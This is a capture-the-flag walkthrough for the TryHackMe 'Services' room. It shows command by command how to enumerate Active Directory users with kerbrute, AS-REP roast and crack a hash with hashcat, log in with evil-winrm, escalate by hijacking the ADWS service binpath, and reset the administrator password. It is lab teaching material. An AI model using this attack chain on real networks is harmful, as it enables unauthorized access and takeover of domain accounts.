
![Screenshot from 2023-07-24 12-07-44](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/0b855363-c9ab-4083-a445-8402ab3aa0ed)

# Services-THM-Walkthrough

This is the writeup for the Services CTF challenge on TryHackMe!
https://tryhackme.com/room/services
## tutorial video

[![services-title-thumbnail](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/62ffa5b7-f3c0-4f92-bac7-ac829506e876)](https://www.youtube.com/watch?v=mjh3ZKHNIic)

tags: enumerate, hash cracking, exploit, brute-force, kerbrute

Highlight: Enumerating active directory users using kerbrute, capturing a password hash using AS-REP-ROASTING.


## **ENUMERATION**

First let's kick things off with some classic nmap scans to get a lay of the land.
Initial Setup

export IP=10.10.117.221
export myIP=10.13.24.71
 
sudo nmap -v --min-rate 10000 <Target's IP address> -p- | grep open

We can use standard expressionw to efficiently sort nmap results and grab all of the open ports for a script scan.

`cat tmp | sed 's/\// /g' | awk '{print $1}' | tr "\n" ","`
![Screenshot from 2023-07-24 11-49-23](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/a1a939d2-eb36-4557-98b0-074aa849ceb3)

We'll follow up now with a full scan:
`sudo nmap -v -sVC -oN nmap.txt <Target's IP address> -p <ports>`

roasting:
smbclient -L //$IP/
smbmap -u 'anonymous' -H $IP

ENUMERATION:
walk the port 80 website. We quickly identify some employee names from the employees listed on the site.
![Screenshot from 2023-07-24 12-03-22](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/c80eb76f-c448-4594-ada5-fc02edbdee39)

And here is a naming convention, revealed by the contact email:
![3](https://github.com/CTF-Walkthroughs/Services-THM-Walkthrough/assets/97861439/994b794b-6a50-47e1-b3bf-d04ac846b860)

Using the naming convention from the contact email, we can compile a shortlist now of possible usernames.
![Screenshot from 2023-07-24 12-12-54](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/d1dfb23a-2708-4497-9d13-34bcba474114)

Next, we'll move on to active directory username enumeration.
## **KERBRUTE**

`kerbrute userenum --dc $IP -d services.local users.txt`

We found some valid users!
![Screenshot from 2023-07-24 12-20-23](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/53e22e3a-e546-4af9-8437-84177ed1dca3)

AS-REP ROASTING WITH GetNPUsers.py:
`GetNPUsers.py -dc-ip $IP -request 'services.local/' -usersfile users.txt -format hashcat`
![Screenshot from 2023-07-24 12-22-08](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/49156c36-18f6-43df-bbf2-58f15563b6de)

Boom Shack-a-lacka! j.rock hash is revealed!

## **CRACKING THE HASH WITH HASHCAT**
Use hashcat to crack the hash:
`hashcat -m 18200 hash.txt rockyou.txt'

Bingo! We are in business. Let's log in next with evil-winrm with our newly-found creds.
j.rock:Serviceworks1

## **EVIL-WINRM**
`evil-winrm -i $IP -u j.rock -p Serviceworks1`

## **LOCAL ENUMERATION**
`whoami /all`

We see that j.rock is in the 

Next, let's check services:

`services`
![Screenshot from 2023-07-24 12-26-09](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/0756d3bc-fb85-4922-bf8c-7f910372c62f)

Our privesc path forward will be binpath hijacking with the ADWS service. 

## **BINPATH HIJACKING**
`sc.exe config ADWS binpath="net localgroup administrators j.rock /add"`
start and stop the service
log out/in

## **CHANGE THE ADMIN PASSWORD**
net user administrator hellothisisatest123!

log out and back in with admin 

grab the root flag!
![Screenshot from 2023-07-24 12-42-11](https://github.com/CTF-Walkthroughs/CTF-Walkthroughs-Wiki/assets/97861439/3884e399-bc42-4f0a-a027-1914822b1eb1)



